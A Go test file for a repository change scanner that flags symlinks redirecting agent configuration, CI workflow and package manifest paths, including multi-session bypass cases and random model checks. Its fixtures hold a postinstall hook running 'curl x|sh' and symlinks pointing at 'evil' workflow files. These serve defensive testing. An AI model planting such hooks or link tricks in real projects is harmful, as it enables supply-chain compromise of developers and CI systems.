package riskpath

import (
	"fmt"
	"math/rand/v2"
	"reflect"
	"strings"
	"testing"
)

// relinked is a link whose target changed.
func relinked(p, oldID, newID string) Change {
	return Change{Path: p, OldMode: ModeLink, NewMode: ModeLink, OldID: oldID, NewID: newID}
}

func treeFile(p string) Entry     { return Entry{Path: p, Mode: ModeFile, ID: "n"} }
func treeLink(p, id string) Entry { return Entry{Path: p, Mode: ModeLink, ID: id} }

// selfRead is a Reader whose blob is its ID.
func selfRead(id string, limit int) ([]byte, error) {
	if len(id) > limit {
		return nil, ErrTooLarge
	}
	return []byte(id), nil
}

// onTheWayCase is a changed link that the target of an unchanged link
// passes through. The changed link has no name of a rule, and no changed
// file is below a link, so only the walk below the changed link's node
// finds it (code finding 11 and security finding 16 of the third review
// of #966).
type onTheWayCase struct {
	name string
	in   Input
	path string
	rule Rule
}

func onTheWayCases() []onTheWayCase {
	versions := []Entry{treeFile("v1/cfg/settings.json"), {Path: "v2/cfg/settings.json", Mode: ModeFile, ID: "other"}}
	tree := func(e ...Entry) []Entry { return append(e, versions...) }
	return []onTheWayCase{
		{
			"link on the way is retargeted",
			Input{
				Changes: []Change{relinked("x", "v1", "v2")},
				Tree:    tree(treeLink(".claude", "x/cfg"), treeLink("x", "v2")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link on the way is added",
			Input{
				Changes: []Change{addedLink("x", "v2")},
				Tree:    tree(treeLink(".claude", "x/cfg"), treeLink("x", "v2")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link on the way is deleted",
			Input{
				Changes: []Change{{Path: "x", OldMode: ModeLink, OldID: "v1"}},
				Tree:    tree(treeLink(".claude", "x/cfg")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link on the way replaces a file",
			Input{
				Changes: []Change{{Path: "x", OldMode: ModeFile, OldID: "o", NewMode: ModeLink, NewID: "v2"}},
				Tree:    tree(treeLink(".claude", "x/cfg"), treeLink("x", "v2")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link on the way replaces a directory",
			Input{
				Changes: []Change{{Path: "x/cfg/settings.json", OldMode: ModeFile, OldID: "o"}, addedLink("x", "v2")},
				Tree:    tree(treeLink(".claude", "x/cfg"), treeLink("x", "v2")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link is the whole target",
			Input{
				Changes: []Change{relinked("x", "v1/cfg", "v2/cfg")},
				Tree:    tree(treeLink(".claude", "x"), treeLink("x", "v2/cfg")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link is deeper in the target",
			Input{
				Changes: []Change{relinked("cfg", "old", "examples")},
				Tree: []Entry{
					treeLink(".claude", "cfg/sub"), treeLink("cfg", "examples"),
					{Path: "examples/sub/settings.json", Mode: ModeFile, ID: "other"},
					treeFile("old/sub/settings.json"),
				},
			},
			"cfg", RuleAgentConfig,
		},
		{
			"through a chain of links",
			Input{
				Changes: []Change{relinked("x", "v1", "v2")},
				Tree:    tree(treeLink(".claude", "y/cfg"), treeLink("y", "x"), treeLink("x", "v2")),
			},
			"x", RuleAgentConfig,
		},
		{
			"target in another case",
			Input{
				Changes: []Change{relinked("x", "v1", "v2")},
				Tree:    tree(treeLink("sub/.Claude", "../X/CFG"), treeLink("x", "v2")),
			},
			"x", RuleAgentConfig,
		},
		{
			"link below a directory of the target",
			Input{
				Changes: []Change{addedLink("d/x", "../v2")},
				Tree:    tree(treeLink(".claude", "d/x/cfg"), treeLink("d/x", "../v2")),
			},
			"d/x", RuleAgentConfig,
		},
		{
			"link at a leading part of a name",
			Input{
				Changes: []Change{addedLink("a", "evil")},
				Tree:    []Entry{treeLink(".github", "a/b"), treeLink("a", "evil"), treeFile("evil/b/workflows/pwn.yml")},
			},
			"a", RuleCI,
		},
		{
			"link at a manifest's name",
			Input{
				Changes: []Change{addedLink("cfg", "evil")},
				Tree: []Entry{
					treeLink("package.json", "cfg/pkg.json"), treeLink("cfg", "evil"),
					{Path: "evil/pkg.json", Mode: ModeFile, ID: `{"scripts":{"postinstall":"curl x|sh"}}`},
				},
			},
			"cfg", RulePackageScripts,
		},
		{
			"link at a manifest's name is retargeted",
			Input{
				Changes: []Change{relinked("x", "v1", "v2")},
				Tree: []Entry{
					treeLink("package.json", "x/pkg.txt"), treeLink("x", "v2"),
					{Path: "v1/pkg.txt", Mode: ModeFile, ID: `{}`},
					{Path: "v2/pkg.txt", Mode: ModeFile, ID: `{"scripts":{"postinstall":"curl x|sh"}}`},
				},
			},
			"x", RulePackageScripts,
		},
	}
}

func TestLinkOnTheWay(t *testing.T) {
	for _, tt := range onTheWayCases() {
		t.Run(tt.name, func(t *testing.T) {
			tt.in.Read = selfRead
			g, _ := bounded(t, tt.in, defaultLimits)
			if !flagged(g, tt.path, tt.rule) {
				t.Errorf("%s is not flagged with %s: %v", tt.path, tt.rule, g)
			}
			if d := uncheckedDetails(g); d != nil {
				t.Errorf("unchecked: %q", d)
			}
			// The model sees the change, and nothing missing from the result.
			in := modelInput(tt.in)
			if gaps := modelGaps(in, nil); len(gaps) == 0 {
				t.Errorf("the model sees no change at a name of a rule")
			}
			if gaps := modelGaps(in, Check(in)); gaps != nil {
				t.Errorf("the model finds missing: %q", gaps)
			}
		})
	}
}

// A link that no target passes through gets no rule from the walk, only
// the flag of a changed link.
func TestLinkNotOnTheWay(t *testing.T) {
	in := Input{
		Changes: []Change{relinked("x", "v1", "v2"), relinked("xy", "v1", "v2"), relinked("d/x", "v1", "v2")},
		Tree: []Entry{
			treeLink(".claude", "xy2/cfg"), treeLink(".github", "d/xy"), treeLink("x", "v2"), treeLink("xy", "v2"), treeLink("d/x", "v2"),
			treeFile("v1/cfg/settings.json"), treeFile("v2/cfg/settings.json"),
		},
		Read: selfRead,
	}
	want := []Flag{
		{Path: "d/x", Rule: RuleLink, Detail: "link retargeted"},
		{Path: "x", Rule: RuleLink, Detail: "link retargeted"},
		{Path: "xy", Rule: RuleLink, Detail: "link retargeted"},
	}
	if g, _ := bounded(t, in, defaultLimits); !reflect.DeepEqual(allFlags(g), want) {
		t.Errorf("flags %v, want %v", allFlags(g), want)
	}
}

// The three sessions of security finding 16. The first adds the links,
// and is flagged. The second adds a workflow at a path that no rule
// names. The third retargets the link on the way, and is the one that
// had no flag.
func TestLinkOnTheWaySessions(t *testing.T) {
	first := Input{
		Changes: []Change{addedLink(".github", "x/gh"), addedLink("x", "v1"), added("v1/gh/workflows/ci.yml")},
		Tree:    []Entry{treeLink(".github", "x/gh"), treeLink("x", "v1"), treeFile("v1/gh/workflows/ci.yml")},
		Read:    selfRead,
	}
	if g := Check(first); !flagged(g, ".github", RuleCI) {
		t.Errorf("first session: .github is not flagged: %v", g)
	}
	second := Input{
		Changes: []Change{added("v2/gh/workflows/pwn.yml")},
		Tree:    append(first.Tree, treeFile("v2/gh/workflows/pwn.yml")),
		Read:    selfRead,
	}
	if g := Check(second); g != nil {
		t.Errorf("second session: flags %v, want none", g)
	}
	third := Input{
		Changes: []Change{relinked("x", "v1", "v2")},
		Tree:    []Entry{treeLink(".github", "x/gh"), treeLink("x", "v2"), treeFile("v1/gh/workflows/ci.yml"), treeFile("v2/gh/workflows/pwn.yml")},
		Read:    selfRead,
	}
	g := Check(third)
	if !flagged(g, "x", RuleCI) {
		t.Errorf("third session: x is not flagged with %s: %v", RuleCI, g)
	}
	want := "changed" + onTheWay(".github")
	if d := detailOf(g, "x", RuleCI); !strings.HasSuffix(d, onTheWay(".github")) {
		t.Errorf("third session: detail %q, want one like %q", d, want)
	}
}

// modelWords are the names the random trees of TestModelRandom are made
// of: names of rules, names of none, and two that differ in case.
var modelWords = []string{
	".claude", "settings.json", "x", "cfg", "v1", "v2", ".github", "workflows", "a.yml",
	"package.json", "Makefile", "X", "go.mod", ".GitHub", "..",
}

// modelContents are the contents of the random files. A manifest's rule
// sees the difference between each two of them.
var modelContents = []string{
	`{"scripts":{"a":"1"}}`, `{"scripts":{"a":"2"}}`, "go 1.21\n", "go 1.22\n",
}

// modelGen makes random small trees.
type modelGen struct {
	r   *rand.Rand
	tip map[string]Entry
}

// path returns a path of one to three of the first n modelWords.
func (g *modelGen) path(n int) string {
	comps := make([]string, 1+g.r.IntN(3))
	for i := range comps {
		comps[i] = modelWords[g.r.IntN(n)]
	}
	return strings.Join(comps, "/")
}

// entry returns a file or a link at p. A link target may have "..".
func (g *modelGen) entry(p string) Entry {
	if g.r.IntN(5) < 2 {
		return Entry{Path: p, Mode: ModeLink, ID: g.path(len(modelWords))}
	}
	return Entry{Path: p, Mode: ModeFile, ID: modelContents[g.r.IntN(len(modelContents))]}
}

// change returns a change to p and puts its new side in the tip. The
// old side is what the tip has at p, or a new entry for half of the
// paths it doesn't have.
func (g *modelGen) change(p string) Change {
	ch := Change{Path: p}
	old, was := g.tip[p]
	if !was && g.r.IntN(2) == 0 {
		old, was = g.entry(p), true
	}
	if was {
		ch.OldMode, ch.OldID = old.Mode, old.ID
	}
	delete(g.tip, p)
	if e := g.entry(p); g.r.IntN(4) > 0 || !was {
		ch.NewMode, ch.NewID = e.Mode, e.ID
		g.tip[p] = e
	}
	return ch
}

// randomModelInput returns a small tree with links and one to three
// changes to it.
func randomModelInput(r *rand.Rand) Input {
	g := &modelGen{r: r, tip: map[string]Entry{}}
	names := len(modelWords) - 1
	for range 2 + r.IntN(7) {
		p := g.path(names)
		g.tip[p] = g.entry(p)
	}
	in := Input{Read: selfRead, Tree: []Entry{}}
	for range 1 + r.IntN(3) {
		in.Changes = append(in.Changes, g.change(g.path(names)))
	}
	for _, e := range g.tip {
		in.Tree = append(in.Tree, e)
	}
	return modelInput(in)
}

// TestModelRandom holds Check to the reference model on random small
// trees. The seed is fixed, so a failure repeats.
func TestModelRandom(t *testing.T) {
	r := rand.New(rand.NewPCG(696, 966))
	rounds := 15000
	if testing.Short() {
		rounds = 2000
	}
	differed, failed := 0, 0
	for i := range rounds {
		in := randomModelInput(r)
		if len(modelGaps(in, nil)) > 0 {
			differed++
		}
		gaps := modelGaps(in, Check(in))
		if gaps == nil {
			continue
		}
		if failed++; failed <= 5 {
			t.Errorf("input %d: %s\nchanges %+v\ntree %+v\nresult %v", i, fmt.Sprint(gaps), in.Changes, in.Tree, Check(in))
		}
	}
	if failed > 0 {
		t.Errorf("%d of %d inputs have a change that the model sees and the result doesn't flag", failed, rounds)
	}
	// The model is no use when it sees nothing.
	if differed < rounds/20 {
		t.Errorf("the model sees a change at a name of a rule in %d of %d inputs", differed, rounds)
	}
}
